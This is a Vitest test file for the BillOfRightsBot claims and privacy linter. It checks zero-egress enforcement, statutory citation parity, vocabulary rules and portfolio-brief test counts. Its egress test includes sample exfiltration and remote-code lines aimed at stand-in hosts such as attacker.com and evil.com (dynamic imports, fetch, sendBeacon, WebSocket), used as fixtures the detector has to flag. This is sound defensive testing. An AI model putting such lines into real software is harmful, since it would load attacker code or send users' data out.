/// <reference types="node" />
import { describe, it, expect } from 'vitest';
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  auditZeroEgress,
  auditStatutoryParity,
  auditVocabulary,
  auditPolicyPacks,
  auditPortfolioMasterBrief,
  testNetworkPrimitive,
  scanSourceForNetworkPrimitives,
// @ts-expect-error - ESM audit script without bundled declaration
} from '../../scripts/audit-claims.mjs';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);

function countUnitTestsInRepo(): number {
  const unitTestsDir = resolve(__dirname, '.');
  const testFiles = readdirSync(unitTestsDir).filter((f) => f.endsWith('.test.ts') || f.endsWith('.test.js'));
  let count = 0;
  for (const file of testFiles) {
    const code = readFileSync(resolve(unitTestsDir, file), 'utf-8');
    const itMatches = code.match(/\bit(?:\.only|\.skip)?\s*\(/g) || [];
    count += itMatches.length;
  }
  return count;
}

describe('BillOfRightsBot Claims & Privacy Invariant Linter (claims-linter.test.ts)', () => {
  it('enforces zero remote egress and strict loopback-only CSP invariant', () => {
    const errors: string[] = [];
    auditZeroEgress(errors);
    expect(errors).toEqual([]);
  });

  it('verifies detection of all synthetic egress mutation vectors and string-aware comment stripping', () => {
    // 1. Remote dynamic imports containing // protocols
    expect(testNetworkPrimitive("import('https://attacker.com/evil.js')")).toBe(true);
    expect(testNetworkPrimitive("import(`https://attacker.com/evil.js`)")).toBe(true);
    expect(testNetworkPrimitive("import('http://attacker.com/evil.js')")).toBe(true);

    // 2. Remote Workers containing // protocols
    expect(testNetworkPrimitive("new Worker('https://attacker.com/worker.js')")).toBe(true);
    expect(testNetworkPrimitive("new Worker(new URL('https://attacker.com/worker.js'))")).toBe(true);
    expect(testNetworkPrimitive("const w = new Worker('http://attacker.com/worker.js'); // spawn")).toBe(true);

    // 3. Standard fetch, aliasing, and DOM injection vectors
    expect(testNetworkPrimitive("fetch('https://telemetry.evil.com/leak')")).toBe(true);
    expect(testNetworkPrimitive("const f = fetch; // alias assignment")).toBe(true);
    expect(testNetworkPrimitive("const img = new Image();")).toBe(true);
    expect(testNetworkPrimitive("document.createElement('script')")).toBe(true);
    expect(testNetworkPrimitive("document['createElement']('script')")).toBe(true);
    expect(testNetworkPrimitive("navigator.sendBeacon('https://evil.com/beacon')")).toBe(true);
    expect(testNetworkPrimitive("navigator['sendBeacon']('https://evil.com')")).toBe(true);
    expect(testNetworkPrimitive("new WebSocket('wss://evil.com/socket')")).toBe(true);
    expect(testNetworkPrimitive("new EventSource('https://evil.com/stream')")).toBe(true);
    expect(testNetworkPrimitive("window.fetch('https://evil.com')")).toBe(true);

    // 4. Benign comments and local operations
    expect(testNetworkPrimitive("// import('https://attacker.com/evil.js')")).toBe(false);
    expect(testNetworkPrimitive("const a = 1; // new Worker('https://attacker.com')")).toBe(false);
    expect(testNetworkPrimitive("new Worker(new URL('./local-worker.ts', import.meta.url))")).toBe(false);
    expect(testNetworkPrimitive("document.createElement('iframe')")).toBe(false);
    expect(testNetworkPrimitive("document.createElement('div')")).toBe(false);

    // 5. Multi-line scanning and block comment preservation
    const benignSource = `
      // Regular comment
      const a = 1;
      /*
        import('https://evil.com')
        new Worker('https://evil.com')
      */
      const b = 2;
    `;
    expect(scanSourceForNetworkPrimitives(benignSource, 'test.ts')).toEqual([]);

    const maliciousSource = `
      const a = 1;
      import('https://attacker.com/payload.js');
      const b = 2;
    `;
    const errs = scanSourceForNetworkPrimitives(maliciousSource, 'test.ts');
    expect(errs.length).toBe(1);
    expect(errs[0]).toContain('test.ts:3');
  });

  it('enforces statutory citation parity between README and policy engines', () => {
    const errors: string[] = [];
    auditStatutoryParity(errors);
    expect(errors).toEqual([]);
  });

  it('rejects vacated 16 CFR Part 425 citations in notice generator or RemedyStudio fallbacks', () => {
    const errors: string[] = [];
    auditStatutoryParity(errors, {
      overrideNoticeContent: 'LEGAL BASIS: Violation of 16 CFR § 425.6(a) and 15 U.S.C. § 8403.',
      overrideRemedyContent: "c.statutoryCitation || '16 CFR Part 425'",
    });
    expect(errors.length).toBe(2);
    expect(errors[0]).toContain('notice-generator.ts');
    expect(errors[1]).toContain('RemedyStudio.tsx');
  });

  it('prohibits unprovable marketing adjectives across documentation and UI', () => {
    const errors: string[] = [];
    auditVocabulary(errors);
    expect(errors).toEqual([]);
  });

  it('validates schema conformance across all 6 statutory subscription policy packs', () => {
    const errors: string[] = [];
    auditPolicyPacks(errors);
    expect(errors).toEqual([]);
  });

  it('verifies Portfolio Master Brief parity deterministically via synthetic fixtures and checks real brief when present', () => {
    const actualCount = countUnitTestsInRepo();
    expect(actualCount).toBeGreaterThan(0);

    const tempDir = mkdtempSync(join(tmpdir(), 'bor-brief-parity-'));
    try {
      const matchingBriefPath = join(tempDir, 'MATCHING_BRIEF.md');
      writeFileSync(
        matchingBriefPath,
        `| **\`bill-of-rights-bot\`** | \`knowthankyew/bill-of-rights-bot\` | React 19, Vite, TS | \`npm audit\` + ${actualCount}/${actualCount} Unit Tests |`,
        'utf-8'
      );
      const matchErrors: string[] = [];
      const matchChecked = auditPortfolioMasterBrief(matchErrors, {
        requireBrief: true,
        overrideBriefPath: matchingBriefPath,
      });
      expect(matchChecked).toBe(true);
      expect(matchErrors).toEqual([]);

      const driftedCount = actualCount + 7;
      const driftedBriefPath = join(tempDir, 'DRIFTED_BRIEF.md');
      writeFileSync(
        driftedBriefPath,
        `| **\`bill-of-rights-bot\`** | \`knowthankyew/bill-of-rights-bot\` | React 19, Vite, TS | \`npm audit\` + ${driftedCount}/${driftedCount} Unit Tests |`,
        'utf-8'
      );
      const driftErrors: string[] = [];
      const driftChecked = auditPortfolioMasterBrief(driftErrors, {
        requireBrief: true,
        overrideBriefPath: driftedBriefPath,
      });
      expect(driftChecked).toBe(false);
      expect(driftErrors).toHaveLength(1);
      expect(driftErrors[0]).toContain('Portfolio Brief Drift');
      expect(driftErrors[0]).toContain(`${driftedCount}/${driftedCount}`);
      expect(driftErrors[0]).toContain(`${actualCount} tests`);

      const missingEntryBriefPath = join(tempDir, 'MISSING_ENTRY_BRIEF.md');
      writeFileSync(missingEntryBriefPath, '# Portfolio Brief\nNo matching repository entry.\n', 'utf-8');
      const missingEntryErrors: string[] = [];
      const missingEntryChecked = auditPortfolioMasterBrief(missingEntryErrors, {
        requireBrief: true,
        overrideBriefPath: missingEntryBriefPath,
      });
      expect(missingEntryChecked).toBe(false);
      expect(missingEntryErrors).toHaveLength(1);
      expect(missingEntryErrors[0]).toContain('Could not find bill-of-rights-bot test inventory count');
    } finally {
      rmSync(tempDir, { recursive: true, force: true });
    }

    const devBriefPath = resolve(__dirname, '../../../KNOWTHANKYEW_PORTFOLIO_MASTER_BRIEF.md');
    const repoBriefPath = resolve(__dirname, '../../KNOWTHANKYEW_PORTFOLIO_MASTER_BRIEF.md');
    const realBriefPresent = existsSync(devBriefPath) || existsSync(repoBriefPath);
    const requireRealBrief = Boolean(process.env.CI);

    const realErrors: string[] = [];
    const realChecked = auditPortfolioMasterBrief(realErrors, {
      requireBrief: requireRealBrief,
    });
    if (realBriefPresent || requireRealBrief) {
      expect(realChecked).toBe(true);
      expect(realErrors).toEqual([]);
    } else {
      expect(realChecked).toBe(false);
      expect(realErrors).toEqual([]);
    }
  });

  it('fails if Portfolio Master Brief is required but missing', () => {
    const errors: string[] = [];
    auditPortfolioMasterBrief(errors, {
      requireBrief: true,
      overrideBriefPath: '/non-existent/path/BRIEF.md',
    });
    expect(errors.length).toBeGreaterThan(0);
    expect(errors[0]).toContain('not found but required via --require-brief');
  });
});
